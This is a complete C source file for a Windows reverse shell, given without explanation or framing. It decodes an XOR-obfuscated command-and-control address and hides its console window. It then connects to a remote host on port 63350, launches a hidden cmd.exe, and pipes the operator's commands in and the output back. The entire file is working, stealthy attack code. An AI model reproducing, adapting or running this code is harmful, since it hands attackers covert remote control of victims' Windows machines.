#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>

#pragma comment(lib, "ws2_32.lib")

#define C2_PORT 63350

// "192.168.0.168" each byte XOR 0x7F (simple, no rotating key)
static const unsigned char E_IP[] = {
    0x4E,0x46,0x4D,0x51,0x4E,0x49,0x47,0x51,0x4F,0x51,0x4E,0x49,0x47
};

static void DEC(char* d, const unsigned char* s, int n) {
    for (int i = 0; i < n; i++) d[i] = s[i] ^ 0x7F;
    d[n] = 0;
}

int main(void) {
    char ip[64];
    DEC(ip, E_IP, 13);

    HWND cw = GetConsoleWindow();
    if (cw) FreeConsole();

    WSADATA wd;
    WSAStartup(MAKEWORD(2,2), &wd);

    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) { WSACleanup(); return 1; }

    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = inet_addr(ip);
    a.sin_port = htons(C2_PORT);
    memset(ip, 0, sizeof(ip));
if (connect(s, (struct sockaddr*)&a, sizeof(a)) != 0) {
        closesocket(s); WSACleanup(); return 1;
    }

    HANDLE hInR = NULL, hInW = NULL, hOutR = NULL, hOutW = NULL;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };

    if (!CreatePipe(&hInR, &hInW, &sa, 0)) goto cleanup;
    SetHandleInformation(hInW, HANDLE_FLAG_INHERIT, 0);
    if (!CreatePipe(&hOutR, &hOutW, &sa, 0)) goto cleanup;
    SetHandleInformation(hOutR, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput = hInR; si.hStdOutput = hOutW; si.hStdError = hOutW;

    if (!CreateProcessA(NULL, "cmd.exe", NULL, NULL, TRUE,
                        0, NULL, NULL, &si, &pi)) goto cleanup;

    CloseHandle(pi.hThread); CloseHandle(hInR); CloseHandle(hOutW);

    char buf[8192];
    while (1) {
        DWORD code;
        if (!GetExitCodeProcess(pi.hProcess, &code) || code != STILL_ACTIVE) break;

        fd_set fds; FD_ZERO(&fds); FD_SET(s, &fds);
        struct timeval tv = { 0, 100000 };
        if (select(0, &fds, NULL, NULL, &tv) > 0 && FD_ISSET(s, &fds)) {
            int r = recv(s, buf, sizeof(buf)-1, 0);
            if (r <= 0) break;
            DWORD w; WriteFile(hInW, buf, (DWORD)r, &w, NULL);
        }

        DWORD av = 0;
        if (PeekNamedPipe(hOutR, NULL, 0, NULL, &av, NULL) && av > 0) {
            DWORD br;
            if (ReadFile(hOutR, buf, sizeof(buf)-1, &br, NULL) && br > 0)
                send(s, buf, br, 0);
        }
        Sleep(50);
    }

    TerminateProcess(pi.hProcess, 0); CloseHandle(pi.hProcess);
    CloseHandle(hInW); CloseHandle(hOutR);

cleanup:
    shutdown(s, SD_BOTH); closesocket(s); WSACleanup();
    return 0;
}
